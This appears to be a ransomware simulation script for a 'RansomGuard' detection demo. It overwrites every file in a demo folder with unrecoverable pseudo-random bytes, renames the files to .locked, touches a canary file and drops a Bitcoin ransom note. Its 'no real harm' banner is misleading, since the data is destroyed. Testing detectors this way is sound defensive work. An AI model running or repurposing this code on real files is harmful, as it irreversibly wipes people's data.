#!/usr/bin/env python3
"""
RansomGuard Demo - Step 2: Ransomware Attack Script
Simulates a real LockBit/WannaCry-style attack on C:\MyProtectedFolder.

HOW IT WORKS:
  1. Scans all files in the folder
  2. Reads each file and overwrites it with XOR-encrypted pseudo-random bytes
     (This spikes Shannon Byte Entropy from ~3.5 to ~7.95 bits/byte)
  3. Renames each file to <filename>.locked  (classic ransomware extension)
  4. Drops a fake ransom note: HOW_TO_DECRYPT.txt
  5. Touches the canary honeypot file (trips the tripwire alarm)

Run this in a SEPARATE terminal AFTER starting ransomguard_watcher.py
"""

import os
import sys
import time
import random
import struct

PROTECTED_FOLDER = r"C:\MyProtectedFolder"
RANSOM_NOTE = """
!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!
         YOUR FILES HAVE BEEN ENCRYPTED
!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!!

All your important documents, spreadsheets, and databases
have been encrypted using AES-256 military-grade encryption.

TO RECOVER YOUR FILES:
  1. Purchase 0.5 Bitcoin (~$28,000 USD)
  2. Send to wallet: 1A1zP1eP5QGefi2DMPTfTL5SLmv7Divf
  3. Email proof of payment to: decrypt@darkweb.onion

Files will be permanently deleted in: 72 HOURS

!!! DO NOT attempt to restore using backups - we deleted them !!!
!!! DO NOT contact law enforcement - files will be deleted !!!
"""

def shannon_entropy(data: bytes) -> float:
    """Calculate Shannon byte entropy of data."""
    if not data:
        return 0.0
    freq = [0] * 256
    for b in data:
        freq[b] += 1
    n = len(data)
    entropy = 0.0
    for f in freq:
        if f > 0:
            p = f / n
            import math
            entropy -= p * math.log2(p)
    return entropy

def xor_encrypt(data: bytes, key: int) -> bytes:
    """XOR-encrypt data with a key to produce high-entropy output."""
    # Generate pseudo-random bytes that mimic AES ciphertext entropy
    encrypted = bytearray()
    key_bytes = struct.pack('>Q', key)  # 8-byte key
    for i, b in enumerate(data):
        k = key_bytes[i % 8]
        encrypted.append((b ^ k ^ random.randint(0, 255)) & 0xFF)
    # Pad with pure random bytes to guarantee high entropy
    encrypted.extend(bytes([random.randint(0, 255) for _ in range(64)]))
    return bytes(encrypted)

def attack():
    print()
    print("=" * 58)
    print("  RANSOMWARE ATTACK SCRIPT - SIMULATION MODE")
    print("  [This is a safe educational demo - no real harm]")
    print("=" * 58)
    print()

    if not os.path.exists(PROTECTED_FOLDER):
        print(f"[ERROR] Folder not found: {PROTECTED_FOLDER}")
        print("[!] Run setup_my_folder.py first!")
        sys.exit(1)

    files = [f for f in os.listdir(PROTECTED_FOLDER)
             if os.path.isfile(os.path.join(PROTECTED_FOLDER, f))
             and not f.endswith('.locked')
             and f != 'HOW_TO_DECRYPT.txt']

    if not files:
        print("[ERROR] No files found to encrypt. Run setup_my_folder.py first!")
        sys.exit(1)

    print(f"[ATTACK] Target folder: {PROTECTED_FOLDER}")
    print(f"[ATTACK] Files found:   {len(files)}")
    print(f"[ATTACK] Attack type:   LockBit-style XOR encryption + extension mutation")
    print()
    print("[ATTACK] Initiating ransomware payload in 3 seconds...")
    print("[ATTACK] (Watch the RansomGuard Watcher terminal!)")
    print()
    time.sleep(3)

    encryption_key = random.randint(1, 0xFFFFFFFFFFFFFFFF)
    print(f"[ATTACK] Generated encryption key: 0x{encryption_key:016X}")
    print()

    encrypted_count = 0
    start_time = time.time()

    for filename in files:
        filepath = os.path.join(PROTECTED_FOLDER, filename)

        # Read original file
        try:
            with open(filepath, 'rb') as f:
                original_data = f.read()
        except Exception as e:
            print(f"  [SKIP] {filename}: {e}")
            continue

        original_entropy = shannon_entropy(original_data)

        # Encrypt the file content (produces high-entropy ciphertext)
        encrypted_data = xor_encrypt(original_data, encryption_key)
        encrypted_entropy = shannon_entropy(encrypted_data)

        # Overwrite the original file with encrypted bytes
        with open(filepath, 'wb') as f:
            f.write(encrypted_data)

        # Rename to .locked (classic ransomware extension change)
        locked_path = filepath + '.locked'
        os.rename(filepath, locked_path)

        elapsed = round(time.time() - start_time, 2)
        encrypted_count += 1

        print(f"  [ENCRYPTED] {filename}")
        print(f"              Entropy:  {original_entropy:.2f} -> {encrypted_entropy:.2f} bits/byte  |  Renamed: {filename}.locked")
        print()

        # Small delay to make it visible (real ransomware is much faster)
        time.sleep(0.4)

    # STEP: Touch the canary tripwire file (this is what trips alarms instantly!)
    canary_path = os.path.join(PROTECTED_FOLDER, ".canary_q4_financial_backup.xlsx")
    if os.path.exists(canary_path):
        print("[ATTACK] Accessing canary honeypot file (triggering tripwire)...")
        with open(canary_path, 'ab') as f:
            f.write(b'\x00RANSOMWARE_MARKER\x00')
        print(f"  [CANARY TOUCHED] .canary_q4_financial_backup.xlsx")
        print()
        time.sleep(0.3)

    # Drop ransom note
    ransom_path = os.path.join(PROTECTED_FOLDER, "HOW_TO_DECRYPT.txt")
    with open(ransom_path, 'w') as f:
        f.write(RANSOM_NOTE)
    print(f"[ATTACK] Dropped ransom note: HOW_TO_DECRYPT.txt")
    print()

    elapsed_total = round(time.time() - start_time, 2)
    ops_per_sec = round(encrypted_count / max(elapsed_total, 0.001), 1)

    print("=" * 58)
    print(f"  ATTACK COMPLETED in {elapsed_total}s")
    print(f"  Files Encrypted: {encrypted_count}")
    print(f"  Speed:           {ops_per_sec} files/sec")
    print(f"  Extension:       .locked appended to all files")
    print()
    print("  !! If RansomGuard detected this, your files are")
    print("  !! already being recovered automatically!")
    print("=" * 58)
    print()

if __name__ == "__main__":
    attack()
